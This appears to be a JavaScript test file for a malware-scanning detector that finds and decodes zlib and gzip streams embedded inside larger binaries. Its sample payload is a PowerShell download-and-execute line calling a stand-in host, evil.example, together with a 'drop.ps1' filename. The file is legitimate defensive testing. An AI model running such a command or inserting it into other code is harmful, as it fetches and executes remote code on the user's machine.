'use strict';
// zlib-embedded.test.js — zlib / gzip streams found inside a larger file.
//
// `Decompressor.inflateEmbedded` decodes a stream in place (raw deflate
// after a self-parsed header, trailer checksum verified) and
// `probeEmbedded` rejects implausible headers cheaply. With them loaded,
// `_findCompressedBlobCandidates` only spends its per-type budget on
// streams that inflate, so a payload deep inside a large binary is found
// even when random bytes before it carry many zlib-looking headers.

const test = require('node:test');
const assert = require('node:assert/strict');
const zlib = require('node:zlib');
const { loadModules, host } = require('../helpers/load-bundle.js');

const ctx = loadModules([
  'src/constants.js',
  'vendor/pako.min.js',
  'src/decompressor.js',
  'src/encoded-content-detector.js',
  'src/decoders/zlib.js',
], { expose: ['Decompressor', 'EncodedContentDetector'] });
const { Decompressor: D, EncodedContentDetector } = ctx;

// Deterministic noise (no crypto: same bytes on every run).
function noise(n, seed) {
  const out = new Uint8Array(n);
  let s = seed >>> 0;
  for (let i = 0; i < n; i++) {
    s = (s * 1103515245 + 12345) >>> 0;
    out[i] = s >>> 24;
  }
  return out;
}
const cat = (...parts) => {
  const out = new Uint8Array(parts.reduce((n, p) => n + p.length, 0));
  let o = 0;
  for (const p of parts) { out.set(p, o); o += p.length; }
  return out;
};
const PAYLOAD = Buffer.from('IEX (New-Object Net.WebClient).DownloadString("http://evil.example/s2")\n'.repeat(40));

for (const [format, encode] of [['zlib', zlib.deflateSync], ['gzip', zlib.gzipSync]]) {
  test(`${format}: an embedded stream decodes and reports its length`, () => {
    const blob = new Uint8Array(encode(PAYLOAD));
    const file = cat(noise(777, 1), blob, noise(4000, 2));
    const r = D.inflateEmbedded(file, 777, format);
    assert.ok(r, 'decoded');
    assert.equal(Buffer.from(r.data).toString(), PAYLOAD.toString());
    assert.equal(r.consumed, blob.length);
    assert.equal(D.probeEmbedded(file, 777, format, 2048), true);
  });

  test(`${format}: a corrupted trailer or body is rejected`, () => {
    const blob = new Uint8Array(encode(PAYLOAD));
    const trailer = cat(blob, noise(64, 3));
    trailer[blob.length - 2] ^= 0xFF;
    assert.equal(D.inflateEmbedded(trailer, 0, format), null);
    const truncated = blob.subarray(0, blob.length >> 1);
    assert.equal(D.inflateEmbedded(truncated, 0, format), null);
  });
}

test('gzip: optional header fields (FNAME, FEXTRA) are skipped', () => {
  const gz = new Uint8Array(zlib.gzipSync(PAYLOAD));
  const extra = Uint8Array.of(4, 0, 0xAA, 0xBB, 0xCC, 0xDD);
  const head = gz.slice(0, 10);
  head[3] = 0x04 | 0x08;
  const file = cat(head, extra, new TextEncoder().encode('drop.ps1\0'), gz.subarray(10));
  const r = D.inflateEmbedded(file, 0, 'gzip');
  assert.ok(r);
  assert.equal(r.data.length, PAYLOAD.length);
});

test('implausible headers are rejected before any inflate', () => {
  assert.equal(D.embeddedHeaderLength(Uint8Array.of(0x78, 0xBB, 0, 0), 0, 'zlib'), -1);  // FDICT set
  assert.equal(D.embeddedHeaderLength(Uint8Array.of(0x1F, 0x8B, 7, 0, 0, 0, 0, 0, 0, 0, 1), 0, 'gzip'), -1);  // CM != 8
  assert.equal(D.embeddedHeaderLength(Uint8Array.of(0x1F, 0x8B, 8, 0xE0, 0, 0, 0, 0, 0, 0, 1), 0, 'gzip'), -1);  // reserved flags
  let accepted = 0;
  for (let k = 0; k < 2000; k++) {
    const b = noise(4096, 1000 + k);
    b[0] = 0x78; b[1] = 0x9C;
    if (D.probeEmbedded(b, 0, 'zlib', 2048)) accepted++;
  }
  assert.ok(accepted < 40, `random zlib headers should almost never probe clean (got ${accepted}/2000)`);
});

test('a payload behind many junk headers still gets a candidate slot', () => {
  // 64 junk "78 9C" headers (more than the 50-per-type budget) before the
  // real stream.
  const junk = [];
  for (let k = 0; k < 64; k++) {
    const j = noise(512, 50 + k);
    j[100] = 0x78; j[101] = 0x9C;
    junk.push(j);
  }
  const blob = new Uint8Array(zlib.deflateSync(PAYLOAD));
  const file = cat(...junk, blob, noise(1024, 9));
  const at = junk.length * 512;
  const d = new EncodedContentDetector();
  const found = host(d._findCompressedBlobCandidates(file, {})).filter(c => c.format === 'zlib');
  assert.ok(found.some(c => c.offset === at), 'real stream is a candidate');
  assert.ok(found.length < 10, 'junk headers do not take slots, got ' + found.length);
});
